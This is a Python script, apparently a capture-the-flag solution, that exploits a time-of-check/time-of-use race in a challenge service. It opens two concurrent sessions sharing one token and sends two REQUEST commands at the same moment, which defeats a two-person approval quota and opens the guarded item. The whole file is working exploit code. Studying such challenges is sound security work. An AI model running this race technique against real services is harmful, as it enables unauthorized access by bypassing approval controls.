"""Challenge 16 TOCTOU via two concurrent `metis remote connect` bridges sharing one session token."""
import json, re, subprocess, threading, time

RUN = "007bf3d052324549b3859f3cf1e0dfaf"
MET = "./.venv/bin/metis"
WD = "./"


def conn(run=RUN):
    return subprocess.Popen([MET, "remote", "connect", run, "0"], cwd=WD,
                            stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)


def read_until(p, token, timeout=6):
    buf = b""
    end = time.time() + timeout
    import os, select
    fd = p.stdout.fileno()
    while token.encode() not in buf and time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if r:
            c = os.read(fd, 4096)
            if not c:
                break
            buf += c
    return buf.decode("utf-8", "replace")


def send(p, line):
    p.stdin.write((line + "\n").encode()); p.stdin.flush()


# setup on connection 1
c1 = conn()
read_until(c1, "確認せよ")
send(c1, "START")
o = read_until(c1, "申請枠は1である")
tok = re.search(r"トークン:\s*([0-9a-f]{16})", o).group(1)
send(c1, "STATUS " + tok)
o = read_until(c1, "申請枠:")
a, b = re.search(r"必要な二名:\s*([a-z]+),\s*([a-z]+)", o).groups()
send(c1, f"CHALLENGE {tok} {a}")
na = re.search(r"nonce\):\s*([0-9a-f]+)", read_until(c1, "申請せよ")).group(1)
send(c1, f"CHALLENGE {tok} {b}")
nb = re.search(r"nonce\):\s*([0-9a-f]+)", read_until(c1, "申請せよ")).group(1)
print("TOKEN", tok, a, na, b, nb, flush=True)

# second connection, ready before firing
c2 = conn("9e33cfd1440249c8a30a3657ccc63b23")
read_until(c2, "確認せよ")

# fire both REQUESTs as close together as possible
send(c1, f"REQUEST {tok} {a} {na}")
send(c2, f"REQUEST {tok} {b} {nb}")
r1 = read_until(c1, "申請枠:", 5)
r2 = read_until(c2, "申請枠:", 5)
print("R1:", r1.replace("\n", " ")[-160:])
print("R2:", r2.replace("\n", " ")[-160:])

send(c1, f"OPEN {tok}")
print("OPEN:", read_until(c1, "\n\n", 5).replace("\n", " ")[-300:])
for c in (c1, c2):
    try:
        send(c, "QUIT"); c.terminate()
    except Exception:
        pass
